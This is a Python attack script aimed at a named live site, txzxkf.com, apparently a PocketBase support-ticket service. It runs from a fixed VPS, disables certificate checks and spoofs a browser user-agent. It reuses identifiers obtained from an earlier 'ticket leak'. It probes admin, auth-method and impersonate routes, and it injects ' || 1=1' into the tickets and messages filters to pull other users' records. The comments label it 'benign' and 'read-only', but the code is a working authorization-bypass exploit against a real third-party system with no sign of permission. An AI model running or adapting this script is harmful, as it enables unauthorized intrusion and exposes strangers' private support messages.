#!/usr/bin/env python3
# Read-only benign probe batch for txzxkf.com (PocketBase 0.27-0.36 route differential,
# public custom endpoints, visitor-context messages re-test). ZERO writes: GET only,
# except two harmless no-auth POSTs with empty JSON body (impersonate route probe).
# Must be executed on VPS 104.248.156.75 (single egress); never from local host.
import json, ssl, http.client, urllib.parse, time, datetime

HOST = "txzxkf.com"          # resolves to 38.55.99.8
V1 = "wvnj5nfobf3u6j2"       # existing test visitor record from phase5 (reused, no new writes)
T1 = "gupwc8nxd7y87t1"       # own test ticket bound to V1
OWNER_CODE = "xnvnnufu"      # owner_code seen in phase5 ticket leak
UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
      "(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36")
CTX = ssl.create_default_context()
CTX.check_hostname = False
CTX.verify_mode = ssl.CERT_NONE

out = {"ts": datetime.datetime.now(datetime.timezone.utc).isoformat(),
       "target": HOST, "egress": "VPS 104.248.156.75", "writes": "none (2 empty-body no-auth POST route probes only)",
       "tests": []}


def req(method, path, body=None, visitor=None, epoch=None, timeout=15):
    h = {"Accept": "application/json", "User-Agent": UA,
         "Origin": "https://" + HOST, "Referer": "https://" + HOST + "/"}
    if visitor:
        h.update({"x-rcs-visitor": visitor, "x-rcs-client": "web",
                  "x-rcs-gate": "", "x-rcs-epoch": str(epoch)})
    data = None
    if body is not None:
        data = json.dumps(body).encode("utf-8")
        h["Content-Type"] = "application/json"
    c = http.client.HTTPSConnection(HOST, 443, timeout=timeout, context=CTX)
    t0 = time.time()
    try:
        c.request(method, path, body=data, headers=h)
        r = c.getresponse()
        raw = r.read(300000)
        st = r.status
    except Exception as e:
        try: c.close()
        except Exception: pass
        return {"method": method, "path": path, "status": -1, "err": repr(e), "ms": int((time.time()-t0)*1000), "raw": b""}
    hd = {k.lower(): v for k, v in r.getheaders()}
    c.close()
    return {"method": method, "path": path, "status": st, "ms": int((time.time()-t0)*1000), "raw": raw, "hd": hd}


def summarize(res, keep_sample=False):
    raw = res.pop("raw", b"")
    res.pop("hd", None)
    txt = raw.decode("utf-8", "replace")
    res["len"] = len(raw)
    try:
        j = json.loads(txt)
    except Exception:
        res["snippet"] = txt[:220].replace("\n", " ")
        return res
    if isinstance(j, dict) and isinstance(j.get("items"), list):
        res["json"] = {
            "totalItems": j.get("totalItems"), "page": j.get("page"), "perPage": j.get("perPage"),
            "n_items": len(j["items"]),
            "item_keys": sorted(j["items"][0].keys()) if j["items"] and isinstance(j["items"][0], dict) else [],
        }
        if keep_sample and j["items"]:
            it = j["items"][0]
            res["json"]["sample_head"] = {k: (str(it.get(k))[:60] if k in ("id", "status", "ticket", "user_id", "ticket_id") else "<omitted>") for k in it}
    else:
        res["json"] = j if len(txt) <= 1200 else {"_truncated": txt[:600]}
    return res


def probe(name, method, path, body=None, visitor=None, epoch=None):
    r = req(method, path, body=body, visitor=visitor, epoch=epoch)
    s = summarize(r)
    s["name"] = name
    out["tests"].append(s)
    print("%-28s %-4s %-78s -> %s %s" % (name, method, path[:78], s.get("status"),
          json.dumps(s.get("json", s.get("snippet", s.get("err"))), ensure_ascii=False)[:150]))
    time.sleep(0.6)
    return s


# A. public custom endpoints
e = probe("epoch", "GET", "/api/rcs/data/epoch")
epoch = 50
try:
    epoch = int(e["json"].get("epoch") or e["json"].get("data", {}).get("epoch") or 50)
except Exception:
    pass
out["epoch"] = epoch
probe("webex_config", "GET", "/api/rcs/app/webex")
probe("block_check", "GET", "/api/rcs/block-check")
probe("links_verify_owner", "GET", "/api/rcs/links/verify?" + urllib.parse.urlencode({"code": OWNER_CODE}))
probe("ref_check_owner", "GET", "/api/rcs/ref/check?" + urllib.parse.urlencode({"code": OWNER_CODE}))

# B. PB route differential / version markers (no auth)
probe("auth_methods_rcs_users", "GET", "/api/collections/rcs_users/auth-methods")
probe("auth_methods_rcs_admins", "GET", "/api/collections/rcs_admins/auth-methods")
probe("auth_methods_tickets", "GET", "/api/collections/tickets/auth-methods")
probe("impersonate_route", "POST", "/api/collections/rcs_users/impersonate/x", body={})

# C. visitor-context read-only re-tests
def q(d):
    return "/api/collections/" + d

base_t = "user_id='%s'" % V1
probe("tickets_baseline", "GET", q("tickets/records?") + urllib.parse.urlencode({"perPage": "1", "filter": base_t}), visitor=V1, epoch=epoch)
probe("tickets_leak_count", "GET", q("tickets/records?") + urllib.parse.urlencode({"perPage": "1", "filter": base_t + " || 1=1"}), visitor=V1, epoch=epoch)
probe("messages_baseline", "GET", q("messages/records?") + urllib.parse.urlencode({"perPage": "1"}), visitor=V1, epoch=epoch)
probe("messages_own_ticket", "GET", q("messages/records?") + urllib.parse.urlencode({"perPage": "1", "filter": "ticket='%s'" % T1}), visitor=V1, epoch=epoch)
probe("messages_leak_count", "GET", q("messages/records?") + urllib.parse.urlencode({"perPage": "1", "filter": "ticket='%s' || 1=1" % T1}), visitor=V1, epoch=epoch)

json.dump(out, open("/root/phase10_tx/pb_route_diff_out.json", "w", encoding="utf-8"), ensure_ascii=False, indent=1)
print("TOTAL requests:", len(out["tests"]))
